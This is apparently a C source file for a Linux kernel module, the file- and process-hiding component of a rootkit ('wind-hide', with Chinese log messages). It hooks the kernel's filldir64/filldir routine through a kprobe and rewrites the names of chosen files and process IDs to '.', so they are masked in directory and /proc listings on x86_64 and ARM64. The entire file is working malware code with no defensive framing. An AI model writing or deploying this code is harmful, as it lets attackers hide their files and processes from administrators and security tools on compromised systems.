#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/namei.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/limits.h>
#include <asm/ptrace.h>
#include "process.h"

#define MAX_HIDDEN_FILES 16
#define MAX_HIDDEN_PIDS  64

static char  hidden_files[MAX_HIDDEN_FILES][NAME_MAX];
static int   hidden_file_count = 0;
static pid_t hidden_pids[MAX_HIDDEN_PIDS];
static int   hidden_pid_count = 0;

static const char dot_name[] = ".";
static struct kprobe kp_filldir;

static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs);

static int ensure_registered(void)
{
	static const char *const cands[] = { "filldir64", "filldir" };
	int ret = -ENOENT;
	int i;

	if (kp_filldir.addr)
		return 0;

	for (i = 0; i < (int)ARRAY_SIZE(cands); i++) {
		memset(&kp_filldir, 0, sizeof(kp_filldir));
		kp_filldir.symbol_name = cands[i];
		kp_filldir.pre_handler = filldir64_pre_handler;
		ret = register_kprobe(&kp_filldir);
		if (ret == 0) {
			pr_info("[wind-hide] kprobe 挂在 %s addr=%px\n",
				cands[i], kp_filldir.addr);
			return 0;
		}
		pr_info("[wind-hide] kprobe 挂 %s 失败 ret=%d\n", cands[i], ret);
		memset(&kp_filldir, 0, sizeof(kp_filldir));
	}
	return ret;
}

static bool name_is_hidden(const char *name, int namlen)
{
	int i;

	for (i = 0; i < hidden_file_count; i++) {
		if (namlen == (int)strlen(hidden_files[i]) &&
		    strncmp(name, hidden_files[i], namlen) == 0)
			return true;
	}

	if (namlen > 0 && namlen <= 8) {
		char buf[16];
		long v;

		memcpy(buf, name, namlen);
		buf[namlen] = '\0';
		if (kstrtol(buf, 10, &v) == 0) {
			for (i = 0; i < hidden_pid_count; i++)
				if (hidden_pids[i] == (pid_t)v)
					return true;
		}
	}
	return false;
}

static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *name;
	int namlen;

	(void)p;

#if defined(CONFIG_ARM64)
	{
		unsigned long long addr = regs->regs[1];
		unsigned long long len  = regs->regs[2];

		name   = (const char *)(uintptr_t)addr;
		namlen = (int)len;
	}
#elif defined(CONFIG_X86_64)
	{
		unsigned long addr = regs->si;
		unsigned long len  = regs->dx;

		name   = (const char *)(uintptr_t)addr;
		namlen = (int)len;
	}
#else
	return 0;
#endif

	if (!name || namlen <= 0 || namlen >= NAME_MAX)
		return 0;

	if (name_is_hidden(name, namlen)) {
#if defined(CONFIG_ARM64)
		regs->regs[1] = (unsigned long long)(uintptr_t)dot_name;
		regs->regs[2] = 1;
#elif defined(CONFIG_X86_64)
		regs->si = (unsigned long)(uintptr_t)dot_name;
		regs->dx = 1;
#endif
	}
	return 0;
}

int hide_file(const char *path)
{
	const char *base;
	size_t base_len;
	int i;
	int ret;

	if (!path)
		return -EINVAL;

	base = strrchr(path, '/');
	base = base ? base + 1 : path;
	base_len = strlen(base);

	if (base_len == 0 || base_len >= NAME_MAX)
		return -EINVAL;

	if (hidden_file_count >= MAX_HIDDEN_FILES)
		return -ENOSPC;

	for (i = 0; i < hidden_file_count; i++)
		if (!strcmp(hidden_files[i], base))
			return ensure_registered();

	strscpy(hidden_files[hidden_file_count], base, NAME_MAX);
	hidden_file_count++;
	ret = ensure_registered();
	if (ret)
		pr_info("[wind-hide] hide_file(%s) 注册探针失败 ret=%d\n", base, ret);
	return ret;
}

int hide_process(pid_t pid)
{
	int i;
	int ret;

	if (pid <= 0)
		return -EINVAL;

	if (hidden_pid_count >= MAX_HIDDEN_PIDS)
		return -ENOSPC;

	for (i = 0; i < hidden_pid_count; i++)
		if (hidden_pids[i] == pid)
			return ensure_registered();

	hidden_pids[hidden_pid_count++] = pid;
	ret = ensure_registered();
	pr_info("[wind-hide] hide_process(pid=%d) 探针 ret=%d 已登记=%d\n",
		pid, ret, hidden_pid_count);
	return ret;
}

int unhide_all(void)
{
	if (kp_filldir.addr) {
		unregister_kprobe(&kp_filldir);
		memset(&kp_filldir, 0, sizeof(kp_filldir));
	}
	memset(hidden_files, 0, sizeof(hidden_files));
	memset(hidden_pids, 0, sizeof(hidden_pids));
	hidden_file_count = 0;
	hidden_pid_count = 0;
	return 0;
}

MODULE_LICENSE("GPL");